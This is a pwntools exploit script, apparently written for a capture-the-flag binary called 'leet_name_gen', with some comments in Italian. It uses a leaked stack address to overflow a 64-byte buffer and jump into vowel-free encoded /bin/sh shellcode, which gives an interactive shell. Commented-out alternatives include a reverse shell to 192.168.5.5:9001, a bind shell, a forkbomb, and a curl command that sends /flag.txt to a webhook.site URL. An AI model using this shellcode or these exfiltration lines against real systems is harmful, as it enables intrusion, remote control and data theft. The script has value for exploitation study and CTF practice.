#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template leet_name_gen
from pwn import *
from pwnlib.encoders import encode

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'leet_name_gen')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX unknown - GNU_STACK missing
# PIE:        No PIE (0x400000)
# Stack:      Executable
# RWX:        Has RWX segments
# Stripped:   No

puts_PLT = exe.plt['puts']
puts_GOT = exe.got['puts']

printf_PLT = exe.plt['printf']
printf_GOT = exe.got['printf']

binsh = 0x7ffff7db4a9a

main = exe.sym['main']

offset = 64

payload_puts = flat(
    b"A" * offset +  b"A"*8,
    p64(printf_PLT),
    p64(main),
    p64(puts_GOT)
)

# shellcode = shellcraft.cat("/flag.txt")   # Trap
shellcode = shellcraft.sh()   # Bye
# shellcode = shellcraft.connect("192.168.5.5",9001)+shellcraft.dupsh() # Trap
# shellcode = shellcraft.forkbomb() # Trap
# shellcode = shellcraft.bindsh(9001,'ipv4') # Trap
# shellcode = shellcraft.execve('/bin/sh',['/bin/sh','-c','curl -d "/flag.txt" https://webhook.site/9d6b3b85-c256-486f-a46d-edd0e5348ee7'],0)    # Bye
# shellcode = shellcraft.amd64.linux.sh() # Bye
# shellcode = shellcraft.amd64.crash()  # Bye

io = start()

print(io.recvuntil(b"[ License code ").decode())


stack_leak_raw = int(io.recvuntil(b" ]",drop=True))  # Me lo stampa in decimale come stringa
stack_leak_hex = hex(stack_leak_raw)

avoid = {'0x61','0x65','0x69','0x6f', '0x41','0x45','0x49','0x4f'}

print(io.recvuntil(b" >> ").decode())

# # 1. Shellcode all'inizio del buffer (verrà eseguito quando RIP punterà qui)
# shellcode_bytes = asm(shellcraft.sh())
# payload = encode(shellcode_bytes, avoid=b'\x61\x65\x69\x6f\x41\x45\x49\x4f')

# # 2. Padding per riempire il resto del buffer fino a RBP
# #    Il buffer è 64 byte, il nostro shellcode occupa meno — riempiamo il resto con 'A'
# payload += b"A" * (64 - len(payload))

# # 3. Sovrascriviamo RBP salvato (altri 8 byte, non ci interessa il suo valore)
# payload += b"B" * 8

# # 4. Sovrascriviamo RIP con l'indirizzo dello stack leakkato
# #    Quando la funzione fa 'ret', salterà qui — cioè all'inizio del nostro shellcode
# payload += p64(stack_leak_raw)

print(stack_leak_hex)

shellcode_bytes = encode(asm(shellcraft.sh()),avoid=b'\x61\x65\x69\x6f\x41\x45\x49\x4f')

payload  = b'\x00'               
payload += shellcode_bytes       
payload += b"A" * (64 - 1 - len(shellcode_bytes)) 
payload += b"B" * 8
payload += p64(stack_leak_raw + 1) 

io.sendline(payload)


io.interactive()

